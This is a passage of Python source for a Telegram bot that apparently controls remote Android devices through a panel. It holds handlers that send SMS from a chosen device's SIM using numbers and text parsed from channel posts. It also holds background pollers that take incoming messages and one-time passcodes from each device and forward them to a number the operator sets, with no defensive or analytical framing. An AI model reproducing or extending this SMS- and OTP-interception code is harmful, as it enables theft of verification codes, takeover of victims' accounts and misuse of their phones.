             "Example: +919876543210\n"
             "/cancel to abort"),
        parse_mode='HTML'
    )
    return WAITING_OTP_NUMBER

async def otp_number_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    number = update.message.text.strip()
    if not re.match(r"^\+?[0-9]{10,15}$", number):
        await update.message.reply_text(
            bold(f"{pe('❌', EMOJI_CANCEL)} Invalid number. Try again."),
            parse_mode='HTML')
        return WAITING_OTP_NUMBER
    set_otp_number(user_id, number)
    await update.message.reply_text(
        bold(f"{pe('✅', EMOJI_SUCCESS)} Forward number set: {number}"),
        parse_mode='HTML')
    await _send_test_sms(update, user_id, number)
    return ConversationHandler.END

async def otp_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        bold(f"{pe('❌', EMOJI_CANCEL)} Cancelled."),
        parse_mode='HTML')
    return ConversationHandler.END

# ============================
# CHANNEL HANDLER
# ============================
def get_user_by_channel(channel_id):
    for uid, cfg in user_configs.items():
        if cfg.get("channel_id") == channel_id:
            return uid
    for uid, st in USER_STATES.items():
        if st.get("channel_id") == channel_id:
            return uid
    return None

async def handle_channel_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.channel_post:
        return
    channel_id = update.channel_post.chat_id
    text = update.channel_post.text or update.channel_post.caption or ""
    if not text.strip():
        return
    user_id = get_user_by_channel(channel_id)
    if not user_id:
        return
    if is_user_stopped(user_id):
        return
    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        return
    device_id = selected["deviceId"]
    from_number = selected.get("simPhoneNumber", "Unknown")
    to_number = None
    msg = None
    fmt1_to = re.search(r"To\s*\(Tap\s*to\s*copy\)\s*[:\-]?\s*\n?\s*([+\d][\d\s\-]{8,15})", text, re.IGNORECASE)
    fmt1_body = re.search(r"Body\s*\(Tap\s*to\s*copy\)\s*[:\-]?\s*\n?\s*([\s\S]+?)(?:\n\s*\n|\n📋|\n📱|\Z)", text, re.IGNORECASE)
    if fmt1_to and fmt1_body:
        to_number = re.sub(r"[\s\-]", "", fmt1_to.group(1)).strip()
        msg = fmt1_body.group(1).strip()
    if not to_number or not msg:
        fmt2_to = re.search(r"(?:📞|📱|☎|To|to)\s*[:\-]\s*([+\d][\d\s\-]{8,15})", text, re.IGNORECASE)
        fmt2_msg = re.search(r"(?:💬|Message|Msg|SMS|Text|Body)\s*[:\-]\s*([^\n]+)", text, re.IGNORECASE)
        if fmt2_to and fmt2_msg:
            to_number = re.sub(r"[\s\-]", "", fmt2_to.group(1)).strip()
            msg = fmt2_msg.group(1).strip()
    if not to_number or not msg:
        fmt3 = re.search(r"One[\-\s]?tap\s*copy\s*[:\-]?\s*\n?\s*(\+?\d{10,15})\s*\|\s*([^\n]+)", text, re.IGNORECASE)
        if fmt3:
            to_number = re.sub(r"[\s\-]", "", fmt3.group(1)).strip()
            msg = fmt3.group(2).strip()
    if not to_number or not msg:
        g_to = re.search(r"(?:To|Number|Num)\s*[:\-]\s*(\+?\d[\d\s\-]{8,15})", text, re.IGNORECASE)
        g_msg = re.search(r"(?:Message|Msg|SMS|Text|Body)\s*[:\-]\s*([^\n]+)", text, re.IGNORECASE)
        if g_to and g_msg:
            to_number = re.sub(r"[\s\-]", "", g_to.group(1)).strip()
            msg = g_msg.group(1).strip()
    if not to_number or not msg:
        j_to = re.search(r"(?:👤|Recipient)\s*[:\-]\s*(\+?\d{10,15})", text, re.IGNORECASE)
        j_msg = re.search(r"(?:📝|Message)\s*[:\-]\s*([^\n]+)", text, re.IGNORECASE)
        if j_to and j_msg:
            to_number = re.sub(r"[\s\-]", "", j_to.group(1)).strip()
            msg = j_msg.group(1).strip()
    if not to_number or not msg:
        lines = [l.strip() for l in text.split("\n") if l.strip()]
        for i, line in enumerate(lines):
            num_match = re.match(r"^\+?(\d{10,15})$", line)
            if num_match and not to_number:
                to_number = num_match.group(1)
                if i + 1 < len(lines):
                    nl = lines[i + 1]
                    if not re.match(r"^(?:To|Body|Message|Msg)\s*\(", nl, re.IGNORECASE):
                        msg = nl
                        break
    if not to_number or not msg:
        return
    msg = msg.strip()
    msg = re.sub(r"\s*[`'\"*]+$", "", msg).strip()
    success = await run_sync(send_sms_command, user_id, device_id,
                              to_number, msg, from_number)
    if success:
        otp = extract_otp_from_text(msg)
        if otp:
            send_otp_with_buttons(
                int(user_id),
                f"{pe('✅', EMOJI_SUCCESS)} Channel OTP Forwarded",
                otp, msg, to_number=to_number
            )
        else:
            send_message_with_copy(
                int(user_id),
                f"{pe('✅', EMOJI_SUCCESS)} Channel SMS Forwarded\n\n"
                f"{pe('📞', EMOJI_PHONE_NUM)} To: {to_number}\n"
                f"{pe('📱', EMOJI_PHONE)} Device: {device_id}\n"
                f"{pe('📶', EMOJI_SIM)} From: {from_number}",
                msg
            )

# ============================
# POLLERS
# ============================
def poll_otp_updates():
    while True:
        try:
            for user_id in list(user_configs.keys()):
                try:
                    if is_user_stopped(user_id):
                        continue
                    otp_number = get_otp_number(user_id)
                    if not otp_number:
                        continue
                    selected = get_selected(user_id)
                    if not selected or not selected.get("deviceId"):
                        continue
                    current_otp = fetch_otp(user_id)
                    if not current_otp:
                        continue
                    if user_id not in last_otp or last_otp[user_id] != current_otp:
                        last_otp[user_id] = current_otp
                        cfg = user_configs.get(user_id)
                        if cfg:
                            cfg["last_otp_value"] = current_otp
                            save_user_configs()
                        device_id = selected["deviceId"]
                        from_number = selected.get("simPhoneNumber", "Unknown")
                        send_sms_command(user_id, device_id, otp_number,
                                          current_otp, from_number)
                        send_otp_with_buttons(
                            int(user_id),
                            f"{pe('🔑', EMOJI_OTP)} OTP Received",
                            current_otp,
                            f"OTP: {current_otp}",
                            to_number=otp_number
                        )
                except Exception as e:
                    logger.error(f"OTP poll error: {e}")
        except Exception as e:
            logger.error(f"OTP loop error: {e}")
        time.sleep(0.1)

def poll_incoming_messages():
    while True:
        try:
            for user_id in list(user_configs.keys()):
                try:
                    if is_user_stopped(user_id):
                        continue
                    forward_number = get_otp_number(user_id)
                    if not forward_number:
                        continue
                    selected = get_selected(user_id)
                    if not selected or not selected.get("deviceId"):
                        continue
                    device_id = selected["deviceId"]
                    from_number = selected.get("simPhoneNumber", "Unknown")
                    cfg = user_configs.get(str(user_id), {})
                    processed_keys = cfg.get("processed_keys", [])
                    processed_device = cfg.get("processed_device")
                    if processed_device != device_id:
                        initialize_processed_keys(str(user_id), device_id)
                        processed_keys = cfg.get("processed_keys", [])
                    processed_set = set(processed_keys)
                    device_msgs, _ = fetch_messages(user_id, device_id)
                    if not device_msgs or not isinstance(device_msgs, dict):
                        continue
                    new_keys = []
                    for msg_key, msg_data in device_msgs.items():
                        if msg_key in processed_set:
                            continue
                        if not is_incoming_message(msg_data):
                            processed_set.add(msg_key)
                            new_keys.append(msg_key)
                            continue
                        extracted = extract_message_data(msg_data)
                        if not extracted or not extracted["text"]:
                            processed_set.add(msg_key)
                            new_keys.append(msg_key)
                            continue
                        msg_text = extracted["text"]
                        sender = extracted.get("sender", "Unknown")
                        success = send_sms_command(user_id, device_id,
                                                    forward_number, msg_text, from_number)
                        processed_set.add(msg_key)
                        new_keys.append(msg_key)
                        if success:
                            otp = extract_otp_from_text(msg_text)
                            if otp:
                                send_otp_with_buttons(
                                    int(user_id),
                                    f"{pe('✅', EMOJI_SUCCESS)} Message Forwarded",
                                    otp, msg_text, sender=sender,
                                    to_number=forward_number
                                )
                            else:
                                send_message_with_copy(
                                    int(user_id),
                                    f"{pe('✅', EMOJI_SUCCESS)} Message Forwarded\n\n"
                                    f"{pe('📞', EMOJI_PHONE_NUM)} To: {forward_number}\n"
                                    f"{pe('👤', EMOJI_SENDER)} Sender: {sender}",
                                    msg_text
                                )
                    if new_keys:
                        processed_keys.extend(new_keys)
                        cfg["processed_keys"] = processed_keys
                        save_user_configs()
                except Exception as e:
                    logger.error(f"Incoming forward error: {e}")
        except Exception as e:
            logger.error(f"Incoming loop error: {e}")
        time.sleep(0.1)

# ============================
# MAIN
# ============================
def main():
    logger.info("=" * 50)
    logger.info(f"🤖 Starting {BOT_NAME} (V28 + Force Join + Smooth)")
    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN not set!")
        return
    logger.info(f"📢 Force join channel: {FORCE_JOIN_CHANNEL}")
    logger.info("=" * 50)

    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/deleteWebhook", timeout=5)
    except:
        pass

    app = Application.builder().token(BOT_TOKEN).post_init(set_bot_commands).build()

    threading.Thread(target=poll_otp_updates, daemon=True).start()
    threading.Thread(target=poll_incoming_messages, daemon=True).start()

    search_conv = ConversationHandler(
        entry_points=[
            CommandHandler("search", search_command),
            CallbackQueryHandler(menu_search_entry, pattern="^menu_search$"),
        ],
        states={
            WAITING_DEVICE_ID: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, search_device_input)
            ]
        },
        fallbacks=[CommandHandler("cancel", search_cancel)],
    )
    app.add_handler(search_conv)

    setup_conv = ConversationHandler(
        entry_points=[
            CommandHandler("setup", setup_start),
            CallbackQueryHandler(menu_setup_entry, pattern="^menu_setup$"),
        ],
        states={
            URL: [MessageHandler(filters.TEXT & ~filters.COMMAND, setup_url)],
            CHANNEL: [MessageHandler(filters.TEXT & ~filters.COMMAND, setup_channel)]
        },
        fallbacks=[CommandHandler("cancel", setup_cancel)],
    )
    app.add_handler(setup_conv)

    setchannel_conv = ConversationHandler(
        entry_points=[
            CommandHandler("setchannel", setchannel_command),
            CallbackQueryHandler(menu_setchannel_entry, pattern="^menu_setchannel$"),
        ],
        states={
            SETCHANNEL_WAIT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, setchannel_input)
            ]
        },
        fallbacks=[CommandHandler("cancel", setchannel_cancel)],
    )
    app.add_handler(setchannel_conv)

    otp_conv = ConversationHandler(
        entry_points=[
            CommandHandler("setotp", setotp_command),
            CallbackQueryHandler(menu_setotp_entry, pattern="^menu_setotp$"),
        ],
        states={
            WAITING_OTP_NUMBER: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, otp_number_input)
            ]
        },
        fallbacks=[CommandHandler("cancel", otp_cancel)],
    )
    app.add_handler(otp_conv)

    app.add_handler(CallbackQueryHandler(check_join_callback, pattern="^check_join$"))
    app.add_handler(CallbackQueryHandler(
        menu_callback,
        pattern="^(menu_devices|menu_list|menu_scan|menu_status|menu_reset)$"
    ))
    app.add_handler(CallbackQueryHandler(menu_home_callback, pattern="^menu_home$"))

    app.add_handler(CallbackQueryHandler(device_callback, pattern="^dev_"))
    app.add_handler(CallbackQueryHandler(sim_callback, pattern="^sim_"))
    app.add_handler(CallbackQueryHandler(
        bot_control_callback, pattern="^bot_(stop|resume)$"
    ))

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("menu", menu_command))
    app.add_handler(CommandHandler("help", help_command))
    app.add_handler(CommandHandler("devices", devices_command))
    app.add_handler(CommandHandler("list", list_command))
    app.add_handler(CommandHandler("resetforward", reset_forward))
    app.add_handler(CommandHandler("scan", scan_command))
    app.add_handler(CommandHandler("status", status_command))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("resume", resume_command))

    app.add_handler(MessageHandler(
        filters.TEXT & filters.ChatType.CHANNEL, handle_channel_message
    ))

    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()